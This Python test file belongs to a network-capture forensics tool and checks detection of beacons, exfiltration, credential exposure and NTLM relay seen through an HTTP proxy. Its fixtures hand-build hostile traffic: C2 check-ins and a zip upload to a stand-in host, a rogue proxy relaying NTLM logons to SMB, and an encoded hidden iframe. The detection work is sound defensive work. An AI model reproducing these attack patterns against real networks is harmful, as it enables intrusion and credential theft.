"""Clients behind a proxy: every connection of theirs ends at the proxy, inside
the network. What counts is the site that it was asked for, and the proxy only
passes it on."""

from __future__ import annotations

from pathlib import Path
from typing import Optional

import pytest
from auth_talk import base64_of, ntlm_challenge, ntlm_offer, ntlm_proof
from make_fixtures import _certificate_record, _client_hello, _fixture_certificate, _server_hello, _tls_record
from ot_talk import CLIENT, T0, save, tcp
from smb_talk import logon_reply, smb2

from pcapper.beacon import BeaconSummary, analyze_beacons
from pcapper.certificates import analyze_certificates
from pcapper.compromised import judged_hosts
from pcapper.creds import analyze_creds
from pcapper.exfil import analyze_exfil
from pcapper.files import _in_step, analyze_files
from pcapper.ioc import analyze_iocs
from pcapper.malware import analyze_malware
from pcapper.ntlm import analyze_ntlm
from pcapper.obfuscation import analyze_obfuscation
from pcapper.reporting import render_beacon_summary, render_tls_summary
from pcapper.services import analyze_services
from pcapper.tls import analyze_tls
from pcapper.utils import asked_of_a_proxy

PROXY, SITE, SITE_IP = "10.0.0.250", "c2.example.org", "93.184.216.34"
OK, HELD = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok", b"HTTP/1.1 200 Connection established\r\n\r\n"
DATA = _tls_record(23, bytes(64))


def _ask(address: str, *, method: str = "GET", more: str = "", body: bytes = b"") -> bytes:
    host = address.split("://")[-1].partition("/")[0]
    length = f"Content-Length: {len(body)}\r\n" if body else ""
    return f"{method} {address} HTTP/1.1\r\nHost: {host}\r\n{more}{length}\r\n".encode() + body


def _hello(name: Optional[str]) -> bytes:
    return _client_hello(sni=name, alpn=[], ciphers=[0xC02F], versions=[0x0303], seed=3)


def _tunnel(site: str, name: Optional[str], *more: tuple[str, bytes], answer: bytes = HELD) -> list[tuple[str, bytes]]:
    return [("c", _ask(site, method="CONNECT")), ("d", answer), ("c", _hello(name)), *more]


def _session(site: str, name: Optional[str]) -> list[tuple[str, bytes]]:
    return _tunnel(site, name, ("d", _server_hello(version=0x0303, cipher=0xC02F, alpn=None, seed=2) + _certificate_record(_fixture_certificate())),
                   ("c", DATA), ("d", DATA))


def _often(said: list[tuple[str, bytes]], *, times: int = 12, every: float = 60.0, at: float = T0, client: str = CLIENT, server: str = PROXY,
           port: int = 3128) -> list:
    return [tcp(port, said, client=client, device=server, sport=40_000 + n, at=at + n * every) for n in range(times)]


def _beacons(folder: Path, *talks: list, name: str = "talk.pcap") -> BeaconSummary:
    packets = sorted((packet for talk in talks for packet in talk), key=lambda packet: float(packet.time))
    return analyze_beacons(save(folder, packets, name=name), show_status=False)


def _titles(summary: object) -> list[tuple[str, str]]:
    return [(str(row["severity"]), str(row["summary"])) for row in summary.detections]  # type: ignore[attr-defined]


@pytest.mark.parametrize("request_line, site", [
    (b"GET http://Example.org/a?b=http://other.org/ HTTP/1.1\r\n", ("example.org", 80)), (b"POST http://example.org:8080/ HTTP/1.1\r\n", ("example.org", 8080)),
    (b"CONNECT example.org:443 HTTP/1.1\r\n", ("example.org", 443)), (b"CONNECT [2001:db8::1]:8443 HTTP/1.1\r\n", ("2001:db8::1", 8443)),
    (b"GET http://user:word@198.51.100.7/ HTTP/1.1\r\n", ("198.51.100.7", 80)), (b"GET https://example.org HTTP/1.1\r\n", ("example.org", 443)),
    (b"GET /a?b=http://other.org/ HTTP/1.1\r\n", None), (b"OPTIONS * HTTP/1.1\r\n", None), (b"CONNECT", None), (b"", None),
])
def test_what_a_proxy_is_asked_for(request_line: bytes, site: Optional[tuple[str, int]]) -> None:
    assert asked_of_a_proxy(request_line) == site


# ---- check-ins on a schedule


@pytest.mark.parametrize("said, severity, title, words", [
    ([("c", _ask(f"http://{SITE}/ca")), ("d", OK)], "warning", "Regular HTTP check-ins", f"HTTP GET /ca on TCP/80, {SITE}"),
    ([("c", _ask(f"http://{SITE_IP}/ca")), ("d", OK)], "high", "Regular HTTP check-ins", f"{SITE_IP}, through the proxy {PROXY}:3128; the server is asked by its address"),
    ([("c", _ask(f"http://{SITE}:81/ca")), ("d", OK)], "high", "Regular HTTP check-ins", "TCP/81 isn't a usual service port"),
    (_tunnel(f"{SITE}:443", None, ("d", DATA)), "warning", "Regular TLS check-ins", f"TLS on TCP/443, {SITE}"),
    (_tunnel(f"{SITE}:443", SITE, ("d", DATA)), "warning", "Regular TLS check-ins", f"TLS on TCP/443, {SITE}"),
    ([("c", _ask(f"{SITE}:443", method="CONNECT")), ("d", HELD), ("c", b"\x01\x02\x03\x04made up"), ("d", b"\x01")], "high", "Regular check-ins",
     "what it sends isn't TLS"),
])
def test_a_beacon_is_judged_by_the_site(tmp_path: Path, said: list, severity: str, title: str, words: str) -> None:
    summary = _beacons(tmp_path, *_often(said))
    row, = summary.detections
    assert (row["severity"], row["summary"], row["src"], row["dst"], row["proxy"]) == (severity, f"{title} with a public host", CLIENT, PROXY, PROXY)
    assert words in str(row["details"]) and f"through the proxy {PROXY}:3128" in str(row["details"])
    assert f"{CLIENT} -> {PROXY}:3128" in render_beacon_summary(summary)


@pytest.mark.parametrize("address", ["http://intranet/x", "http://10.0.0.80/x", "http://www.windowsupdate.com/x"])
def test_sites_that_are_no_business_of_malware(tmp_path: Path, address: str) -> None:
    summary = _beacons(tmp_path, *_often([("c", _ask(address)), ("d", OK)]))
    assert summary.beacons and not summary.detections


@pytest.mark.parametrize("asks, answer", [
    (_ask(f"http://{SITE}/ca"), b"HTTP/1.1 407 Proxy Authentication Required\r\n\r\n"), (_ask(f"http://{SITE}/ca"), b"HTTP/1.1 504 Gateway Timeout\r\n\r\n"),
    (_ask(f"{SITE}:443", method="CONNECT"), b"HTTP/1.1 403 Forbidden\r\n\r\n"),
])
def test_what_the_proxy_answers_is_no_word_of_the_site(tmp_path: Path, asks: bytes, answer: bytes) -> None:
    assert _titles(_beacons(tmp_path, *_often([("c", asks), ("d", answer)]))) == [("warning", "Regular attempts to reach a public host")]


def test_one_connection_for_many_sites(tmp_path: Path) -> None:
    """A browser goes on beside it: neither its requests nor its bytes are the
    beacon's."""
    beacon, said = _ask(f"http://{SITE}/ca"), []
    for number in range(40):
        said += [("c", beacon), ("d", OK)] if number % 4 == 0 else [("c", _ask(f"http://www{number}.example.net/{number * 7919}")), ("d", OK + bytes(5_000))]
    row, = (one for one in _beacons(tmp_path, tcp(3128, said, device=PROXY)).beacons if one.names == [SITE])
    assert (row.count, row.interval, row.sent, row.received) == (10, 8.0, len(beacon), len(OK))


def test_a_server_that_is_asked_with_its_whole_address_is_no_proxy(tmp_path: Path) -> None:
    summary = _beacons(tmp_path, *_often([("c", _ask("http://10.0.0.80/x")), ("d", OK)], server="10.0.0.80", port=80))
    assert [(one.server, one.through) for one in summary.beacons] == [("10.0.0.80", "")] and not summary.detections


def test_both_sides_of_the_proxy_are_one_beacon(tmp_path: Path) -> None:
    inside = _often([("c", _ask(f"http://{SITE}/ca")), ("d", OK)])
    outside = _often([("c", _ask("/ca").replace(b"Host: ", f"Host: {SITE}".encode())), ("d", OK)], client=PROXY, server=SITE_IP, port=80, at=T0 + 0.2)
    summary = _beacons(tmp_path, *inside, *outside)
    assert [(row["src"], row["proxy"]) for row in summary.detections] == [(CLIENT, PROXY)]
    assert [one.expected for one in summary.beacons if one.client == PROXY] == ["asked of it as a proxy"]


# ---- TLS through CONNECT


def test_certificates_are_judged_by_the_site(tmp_path: Path) -> None:
    path = save(tmp_path, tcp(3128, _session("evil.example.org:443", None), device=PROXY))
    row, = analyze_certificates(path, show_status=False).detections
    assert (row["severity"], row["summary"], row["dst"], row["proxy"]) == ("high", "Self-signed certificate accepted", PROXY, PROXY)
    assert "asked for evil.example.org" in str(row["details"])
    by_address = save(tmp_path, tcp(3128, _session(f"{SITE_IP}:443", None), device=PROXY), name="address.pcap")
    assert f"asked for by its address, {SITE_IP}" in str(analyze_certificates(by_address, show_status=False).detections[0]["details"])
    of_the_network = save(tmp_path, tcp(3128, _session("10.0.0.80:443", None), device=PROXY), name="inside.pcap")
    assert not [row for row in _titles(analyze_certificates(of_the_network, show_status=False)) if row[0] == "high"]


def test_one_server_under_many_names_is_one_finding(tmp_path: Path) -> None:
    talks = [tcp(3128, _session(f"www.made{n}up.com:443", f"www.made{n}up.com"), device=PROXY, sport=40_000 + n) for n in range(5)]
    row, = analyze_certificates(save(tmp_path, *talks), show_status=False).detections
    assert "asked for www.made0up.com and 4 other names" in str(row["details"]) and "5 connections" in str(row["details"])


def test_each_site_has_its_own_row(tmp_path: Path) -> None:
    talks = [tcp(3128, _session(f"{name}:443", name), device=PROXY, sport=40_000 + n) for n, name in enumerate(("a.example.org", "b.example.org"))]
    summary = analyze_tls(save(tmp_path, *talks), show_status=False)
    assert {(row.asked, row.server_ip, row.session_count) for row in summary.servers} == {("a.example.org:443", PROXY, 1), ("b.example.org:443", PROXY, 1)}
    assert f"proxy {PROXY}" in render_tls_summary(summary)
    assert analyze_tls(save(tmp_path, *talks), show_status=False, hostname_query="b.example").session_count == 1


def test_a_tunnel_service_behind_a_proxy(tmp_path: Path) -> None:
    summary = analyze_tls(save(tmp_path, tcp(3128, _session("made-up.trycloudflare.com:443", "made-up.trycloudflare.com"), device=PROXY)), show_status=False)
    assert any("trycloudflare.com" in str(row["details"]) and row.get("attack") == "T1572" for row in summary.detections)


# ---- the other reports


def test_the_proxy_does_not_run_what_the_sites_run(tmp_path: Path) -> None:
    old = b"HTTP/1.1 200 OK\r\nServer: Apache/2.2.3 PHP/5.2.17\r\nContent-Length: 2\r\n\r\nok"
    proxied = analyze_services(save(tmp_path, tcp(3128, [("c", _ask(f"http://{SITE}/")), ("d", old)], device=PROXY)), show_status=False)
    direct = analyze_services(save(tmp_path, tcp(80, [("c", _ask("/")), ("d", old)], device=PROXY), name="direct.pcap"), show_status=False)
    assert _titles(direct) == [("low", "Outdated server software")] and not proxied.detections
    assert not proxied.assets[0].software and proxied.assets[0].service_name.startswith("HTTP")


@pytest.mark.parametrize("header, title", [("Authorization", "Password in clear text over the internet"), ("Proxy-Authorization", "Password in clear text")])
def test_whom_a_password_is_for(tmp_path: Path, header: str, title: str) -> None:
    asks = _ask(f"http://{SITE}/", more=f"{header}: Basic Ym9iOm1hZGUtdXA=\r\n")  # bob:made-up
    row, = analyze_creds(save(tmp_path, tcp(3128, [("c", asks), ("d", OK)], device=PROXY)), show_status=False).detections
    assert row["summary"] == title and ("proxy" in row) == (header == "Authorization")


def test_programs_that_sites_did_not_deliver(tmp_path: Path) -> None:
    none = b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"
    said = [part for site in ("a.example.org", "b.example.org") for part in (("c", _ask(f"http://{site}/bb.exe")), ("d", none))]
    row, = (one for one in analyze_malware(save(tmp_path, tcp(3128, said, device=PROXY)), show_status=False).detections if "none received" in one["summary"])
    assert "http://a.example.org/bb.exe, http://b.example.org/bb.exe: answered 404" in str(row["details"])


@pytest.mark.parametrize("asks, answer, title", [
    (_ask(f"http://{SITE_IP}/x"), OK, "Listed address contacted"), (_ask(f"{SITE_IP}:443", method="CONNECT"), HELD, "Listed address contacted"),
    (_ask(f"{SITE_IP}:443", method="CONNECT"), b"HTTP/1.1 403 Forbidden\r\n\r\n", "Listed address contacted, no answer"),
])
def test_a_listed_address_that_only_the_proxy_goes_to(tmp_path: Path, asks: bytes, answer: bytes, title: str) -> None:
    listed = tmp_path / "list.txt"
    listed.write_text(SITE_IP, encoding="utf-8")
    row, = analyze_iocs(save(tmp_path, tcp(3128, [("c", asks), ("d", answer)], device=PROXY)), listed, show_status=False).detections
    assert (row["summary"], row["src"], row["dst"]) == (title, CLIENT, PROXY)


def test_a_file_sent_to_a_site(tmp_path: Path) -> None:
    body = (b'--x\r\nContent-Disposition: form-data; name="f"; filename="plans.zip"\r\nContent-Type: application/zip\r\n\r\nPK\x05\x06' + bytes(18) + b"\r\n--x--\r\n")
    asks = _ask(f"http://{SITE}/up", method="POST", more="Content-Type: multipart/form-data; boundary=x\r\n", body=body)
    row, = analyze_exfil(save(tmp_path, tcp(3128, [("c", asks), ("d", OK)], device=PROXY)), show_status=False).detections
    assert row["summary"] == "Files sent to a public server" and row["proxy"] == PROXY and f"to {SITE}, through a proxy" in str(row["details"])


def _logon(address: str, header: str, status: int, challenge: bytes) -> list[tuple[str, bytes]]:
    wants = {401: "WWW-Authenticate", 407: "Proxy-Authenticate"}[status]
    return [("c", _ask(address, more=f"{header}: NTLM {base64_of(ntlm_offer())}\r\n")),
            ("d", f"HTTP/1.1 {status} Wanted\r\n{wants}: NTLM {base64_of(ntlm_challenge(challenge))}\r\nContent-Length: 0\r\n\r\n".encode()),
            ("c", _ask(address, more=f"{header}: NTLM {base64_of(ntlm_proof())}\r\n")), ("d", OK)]


def test_a_logon_that_a_proxy_was_asked_to_pass_on(tmp_path: Path) -> None:
    challenge = b"\x5c" * 8
    inside = tcp(3128, _logon(f"http://{SITE}/", "Authorization", 401, challenge), device=PROXY)
    outside = tcp(80, _logon("/", "Authorization", 401, challenge), client=PROXY, device=SITE_IP, at=T0 + 0.5)
    assert not [row for row in analyze_ntlm(save(tmp_path, inside, outside), show_status=False).detections if "passed on" in str(row["summary"])]


def test_a_false_proxy_that_wants_the_logon_for_itself(tmp_path: Path) -> None:
    """What a tool for relaying logons does, once a computer takes it for its proxy."""
    def framed(message: bytes) -> bytes:
        return b"\0" + len(message).to_bytes(3, "big") + message

    challenge = b"\x5c" * 8
    inside = tcp(3128, _logon(f"http://{SITE}/", "Proxy-Authorization", 407, challenge), device=PROXY)
    onward = tcp(445, [("c", framed(smb2(1, bytes(24) + ntlm_offer(), session=0))),
                       ("d", framed(smb2(1, bytes(8) + ntlm_challenge(challenge), reply=True, status=0xC0000016))),
                       ("c", framed(smb2(1, bytes(24) + ntlm_proof()))), ("d", framed(logon_reply(0)))], client=PROXY, device="10.0.0.9", at=T0 + 0.5)
    rows = [row for row in analyze_ntlm(save(tmp_path, inside, onward), show_status=False).detections if "passed on" in str(row["summary"])]
    assert [(row["severity"], row["src"]) for row in rows] == [("critical", PROXY)]


def test_the_proxy_is_not_called_infected() -> None:
    row = {"severity": "high", "summary": "Regular HTTP check-ins with a public host", "attack": "T1071.001", "source": "Beacons", "ts": T0}
    inside, own = {**row, "src": CLIENT, "dst": PROXY, "proxy": PROXY}, {**row, "src": PROXY, "dst": SITE_IP}
    assert {host.ip for host in judged_hosts([inside, own], {}, [])[0]} == {CLIENT}
    other = {**own, "summary": "Data tunnelled through DNS (iodine)", "attack": "T1071.004"}
    assert {host.ip for host in judged_hosts([inside, own, other], {}, [])[0]} == {CLIENT, PROXY}


def test_hidden_code_names_the_proxy(tmp_path: Path) -> None:
    frame = b'<iframe src="http://made-up.example.net/a/page.html" width="1" height="1" style="visibility:hidden"></iframe>'
    page = b"<html><script>var made = '" + b"".join(b"%%%02X" % byte for byte in frame) + b"';</script></html>"
    answer = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n" % len(page) + page
    rows = analyze_obfuscation(save(tmp_path, tcp(3128, [("c", _ask(f"http://{SITE}/a.html")), ("d", answer)], device=PROXY)), show_status=False).detections
    assert [(row["summary"], row.get("proxy")) for row in rows] == [("Page code hidden by encoding", PROXY)]


# ---- answers without their request


def test_an_answer_whose_request_the_capture_lacks() -> None:
    assert _in_step([10, 20], [12, 22]) == [0, 1] and _in_step([10, 20, 30], [12]) == [0]
    assert _in_step([10, 20], [5, 12, 22]) == [-1, 0, 1]  # the first came before anything was asked
    assert _in_step([], [5]) == [-1] and _in_step([10], [12, 13]) == [0, -1]


def test_a_program_is_told_with_the_host_that_was_asked_for_it(tmp_path: Path) -> None:
    script = b"HTTP/1.1 200 OK\r\nContent-Disposition: attachment; filename=%s\r\nContent-Length: 9\r\n\r\nmade up %d"
    talk = tcp(80, [("c", _ask("/1").replace(b"Host: ", b"Host: a.example.org")), ("d", script % (b"one.bat", 1)),
                    ("c", _ask("/2").replace(b"Host: ", b"Host: b.example.org")), ("d", script % (b"two.bat", 2))], device=SITE_IP)
    del talk[3]  # the first request
    hosts = {item.filename: item.hostname for item in analyze_files(save(tmp_path, talk), show_status=False).artifacts}
    assert hosts == {"one.bat": None, "two.bat": "b.example.org"}
